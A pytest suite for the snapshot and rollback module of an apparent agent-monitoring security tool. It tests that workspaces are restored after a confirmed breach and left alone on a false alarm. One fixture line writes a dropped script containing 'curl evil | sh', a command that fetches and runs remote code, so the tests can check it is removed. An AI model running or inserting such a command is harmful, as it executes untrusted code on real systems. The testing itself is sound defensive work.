import os
import time
from types import SimpleNamespace

import pytest

from core.snapshot import SnapshotError, SnapshotManager, copy_tree, rollback, sync_tree, tree_size


def build(ws):
    (ws / "src").mkdir(parents=True)
    (ws / "src" / "a.py").write_text("print('a')\n")
    (ws / "src" / "b.py").write_text("print('b')\n")
    (ws / "README.md").write_text("hello\n")
    (ws / "link").symlink_to("README.md")
    os.chmod(ws / "src" / "a.py", 0o755)


def wreck(ws):
    (ws / "src" / "a.py").write_text("corrupted")
    (ws / "src" / "b.py").unlink()
    (ws / "README.md").unlink()
    (ws / "dropped.sh").write_text("curl evil | sh")
    (ws / "newdir").mkdir()
    (ws / "newdir" / "x").write_text("x")


def listing(ws):
    out = {}
    for p in sorted(ws.rglob("*")):
        rel = p.relative_to(ws).as_posix()
        out[rel] = os.readlink(p) if p.is_symlink() else (p.read_text() if p.is_file() else "<dir>")
    return out


def test_copy_tree_and_sync_tree_roundtrip(tmp_path):
    ws, snap = tmp_path / "ws", tmp_path / "snap"
    build(ws)
    before = listing(ws)
    copy_tree(ws, snap)
    assert listing(snap) == before
    assert (snap / "src" / "a.py").stat().st_mode & 0o777 == 0o755
    wreck(ws)
    stats = sync_tree(snap, ws)
    assert listing(ws) == before
    assert stats["removed"] == 2 and stats["restored"] >= 3
    assert (ws / "src" / "a.py").stat().st_mode & 0o777 == 0o755


def test_sync_replaces_a_file_with_a_directory_and_back(tmp_path):
    src, dst = tmp_path / "src", tmp_path / "dst"
    (src / "d").mkdir(parents=True)
    (src / "d" / "f").write_text("1")
    (src / "f").write_text("2")
    (dst / "f").mkdir(parents=True)
    (dst / "f" / "inner").write_text("x")
    (dst / "d").write_text("was a file")
    sync_tree(src, dst)
    assert listing(dst) == listing(src)


def test_same_size_same_mtime_forgery_is_still_restored(tmp_path):
    src, dst = tmp_path / "src", tmp_path / "dst"
    src.mkdir(); dst.mkdir()
    (src / "f").write_text("good")
    (dst / "f").write_text("evil")
    st = (src / "f").stat()
    os.utime(dst / "f", ns=(st.st_atime_ns, st.st_mtime_ns))
    sync_tree(src, dst)
    assert (dst / "f").read_text() == "good"


def manager(tmp_path, **kw):
    kw.setdefault("interval_s", 0)
    return SnapshotManager(tmp_path / "vault", backend="copy", **kw)


def test_breach_rolls_back_to_the_checkpoint_taken_before_the_trip(tmp_path):
    ws = tmp_path / "ws"
    build(ws)
    before = listing(ws)
    m = manager(tmp_path)
    assert m.protect(ws)
    assert m.hold(1, ws)
    wreck(ws)
    manifest = m.commit(1, "incident-1")
    assert manifest.is_file()
    report = rollback(tmp_path / "vault", "incident-1")
    assert listing(ws) == before
    assert report.removed == 2 and not report.dry_run


def test_rollback_accepts_an_incident_path(tmp_path):
    ws = tmp_path / "ws"
    build(ws)
    m = manager(tmp_path)
    m.protect(ws); m.hold(1, ws); m.commit(1, "incident-7")
    (ws / "x").write_text("x")
    rollback(tmp_path / "vault", str(tmp_path / "vault" / "incident-7"))
    assert not (ws / "x").exists()


def test_dry_run_changes_nothing_but_reports(tmp_path):
    ws = tmp_path / "ws"
    build(ws)
    m = manager(tmp_path)
    m.protect(ws); m.hold(1, ws); m.commit(1, "incident-1")
    wreck(ws)
    wrecked = listing(ws)
    report = rollback(tmp_path / "vault", "incident-1", dry_run=True)
    assert listing(ws) == wrecked
    assert report.dry_run and report.removed == 2 and report.restored >= 3


def test_a_checkpoint_taken_after_the_trip_cannot_replace_the_held_one(tmp_path):
    ws = tmp_path / "ws"
    build(ws)
    before = listing(ws)
    m = manager(tmp_path)
    m.protect(ws)
    m.hold(1, ws)
    wreck(ws)
    m.checkpoint(ws)  # a clean window from another agent sharing the workspace
    deadline = time.time() + 5
    while m._space(ws).busy and time.time() < deadline:
        time.sleep(0.01)
    m.commit(1, "incident-1")
    rollback(tmp_path / "vault", "incident-1")
    assert listing(ws) == before


def test_false_alarm_releases_the_hold_and_frees_the_checkpoint(tmp_path):
    ws = tmp_path / "ws"
    build(ws)
    m = manager(tmp_path)
    m.protect(ws)
    m.hold(1, ws)
    (ws / "more.txt").write_text("legit")
    m.checkpoint(ws)
    while m._space(ws).busy:
        time.sleep(0.01)
    first = next(p for w, p in m._held.values())
    m.release(1)
    assert not first.exists()  # superseded and no longer needed
    assert m.commit(1, "incident-x") is None


def test_checkpoints_are_throttled(tmp_path):
    ws = tmp_path / "ws"
    build(ws)
    m = manager(tmp_path, interval_s=3600)
    m.protect(ws)
    first = m._space(ws).latest
    m.checkpoint(ws)
    time.sleep(0.1)
    assert m._space(ws).latest == first


def test_trip_before_any_checkpoint_has_no_rollback(tmp_path):
    ws = tmp_path / "ws"
    build(ws)
    m = manager(tmp_path)
    assert m.hold(1, ws) is False
    assert m.commit(1, "incident-1") is None
    with pytest.raises(SnapshotError, match="no rollback is recorded"):
        rollback(tmp_path / "vault", "incident-1")


def test_oversized_workspace_is_skipped(tmp_path):
    ws = tmp_path / "ws"
    build(ws)
    m = manager(tmp_path, max_bytes=5)
    assert m.protect(ws) is False
    assert tree_size(ws) > 5


def test_the_vault_inside_the_workspace_is_not_copied_into_itself(tmp_path):
    ws = tmp_path / "ws"
    build(ws)
    m = SnapshotManager(ws / "vault", backend="copy", interval_s=0)
    (ws / "vault").mkdir()
    (ws / "vault" / "secret-incident").write_text("evidence")
    m.protect(ws); m.hold(1, ws); m.commit(1, "incident-1")
    (ws / "x").write_text("x")
    rollback(ws / "vault", "incident-1")
    assert (ws / "vault" / "secret-incident").read_text() == "evidence"  # untouched by the restore
    snap = m._space(ws).latest
    assert not (snap / "vault").exists()


def test_btrfs_backend_uses_subvolume_snapshots(tmp_path):
    calls = []

    def fake_run(cmd, **kw):
        calls.append(cmd)
        if cmd[:3] == ["btrfs", "subvolume", "snapshot"]:
            from core.snapshot import copy_tree as ct
            ct(__import__("pathlib").Path(cmd[-2]), __import__("pathlib").Path(cmd[-1]))
        return SimpleNamespace(returncode=0, stdout="", stderr="")

    ws = tmp_path / "ws"
    build(ws)
    m = SnapshotManager(tmp_path / "vault", backend="btrfs", interval_s=0, run=fake_run)
    m.protect(ws)
    assert calls[0][:4] == ["btrfs", "subvolume", "snapshot", "-r"]
    m.hold(1, ws); m.commit(1, "incident-1")
    (ws / "x").write_text("x")
    rollback(tmp_path / "vault", "incident-1")
    assert not (ws / "x").exists()


def test_overlay_refuses_to_mount_over_a_workspace_in_use(tmp_path, monkeypatch):
    ws = tmp_path / "ws"
    build(ws)
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    m = SnapshotManager(tmp_path / "vault", backend="overlay", run=lambda *a, **k: SimpleNamespace(returncode=0, stderr=""))
    monkeypatch.chdir(ws)
    with pytest.raises(SnapshotError, match="already uses"):
        m.protect(ws, pids=[os.getpid()])


def test_overlay_needs_root(tmp_path):
    if os.geteuid() == 0:
        pytest.skip("running as root")
    ws = tmp_path / "ws"
    build(ws)
    with pytest.raises(SnapshotError, match="needs root"):
        SnapshotManager(tmp_path / "vault", backend="overlay").protect(ws)


def test_overlay_mount_and_rollback_commands(tmp_path, monkeypatch):
    calls = []
    monkeypatch.setattr(os, "geteuid", lambda: 0)

    def fake_run(cmd, **kw):
        calls.append(cmd)
        return SimpleNamespace(returncode=0, stdout="", stderr="")

    ws = tmp_path / "ws"
    build(ws)
    m = SnapshotManager(tmp_path / "vault", backend="overlay", run=fake_run)
    m.protect(ws)
    mount = calls[0]
    assert mount[:4] == ["mount", "-t", "overlay", "cassandra-overlay"] and mount[-1] == str(ws.resolve())
    assert "lowerdir=" in mount[5] and "upperdir=" in mount[5]
    assert m.hold(1, ws)
    upper = tmp_path / "vault" / ".rollback"
    (next(upper.glob("*/overlay/upper"))).joinpath("changed").write_text("agent wrote this")
    m.commit(1, "incident-1")
    report = rollback(tmp_path / "vault", "incident-1", run=fake_run)
    assert [c[0] for c in calls] == ["mount", "umount", "mount"]
    assert report.backend == "overlay" and report.removed == 1
    discarded = tmp_path / "vault" / ".rollback" / "incident-1-discarded-upper"
    assert (discarded / "changed").read_text() == "agent wrote this"  # kept as evidence


def test_bad_backend_is_rejected(tmp_path):
    with pytest.raises(ValueError):
        SnapshotManager(tmp_path, backend="zfs")


# -- orchestrator integration ---------------------------------------------------------------


def _swarm(tmp_path, verdict, manager_):
    import subprocess
    import sys

    from core import CassandraCore, QuarantineVault, SwarmOrchestrator
    from core.audit_engine import AuditEngine, AuditResult

    class Hot:
        def score(self, telemetry, intent):
            return (0.99, [1.0]) if "ATTACK" in telemetry else (0.0, [0.0])

    class Judge(AuditEngine):
        def audit(self, bundle):
            return AuditResult(verdict, 5, "x")

    proc = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    orch = SwarmOrchestrator(CassandraCore(scorer=Hot()), Judge(), QuarantineVault(tmp_path / "vault"), snapshots=manager_)
    orch.register(proc.pid)
    return orch, proc


def test_confirmed_breach_records_a_rollback_and_false_alarm_does_not(tmp_path):
    from core.audit_engine import AuditVerdict
    from core.orchestrator import TelemetryEvent

    ws = tmp_path / "ws"
    build(ws)
    before = listing(ws)
    m = manager(tmp_path)
    m.protect(ws)
    orch, proc = _swarm(tmp_path, AuditVerdict.BREACH_CONFIRMED, m)
    try:
        events = [TelemetryEvent(proc.pid, "all good", workspace=ws), TelemetryEvent(proc.pid, "ATTACK", workspace=ws)]
        [incident] = orch.run(iter(events))
        wreck(ws)
        report = rollback(tmp_path / "vault", incident.vault_path.name)
        assert listing(ws) == before and report.removed == 2
    finally:
        proc.kill(); proc.wait()


def test_false_alarm_leaves_no_rollback_manifest(tmp_path):
    from core.audit_engine import AuditVerdict
    from core.orchestrator import TelemetryEvent

    ws = tmp_path / "ws"
    build(ws)
    m = manager(tmp_path)
    m.protect(ws)
    orch, proc = _swarm(tmp_path, AuditVerdict.FALSE_ALARM, m)
    try:
        orch.run(iter([TelemetryEvent(proc.pid, "ATTACK", workspace=ws)]))
        assert not list((tmp_path / "vault" / ".rollback").glob("*.json"))
        assert not m._held
    finally:
        proc.kill(); proc.wait()
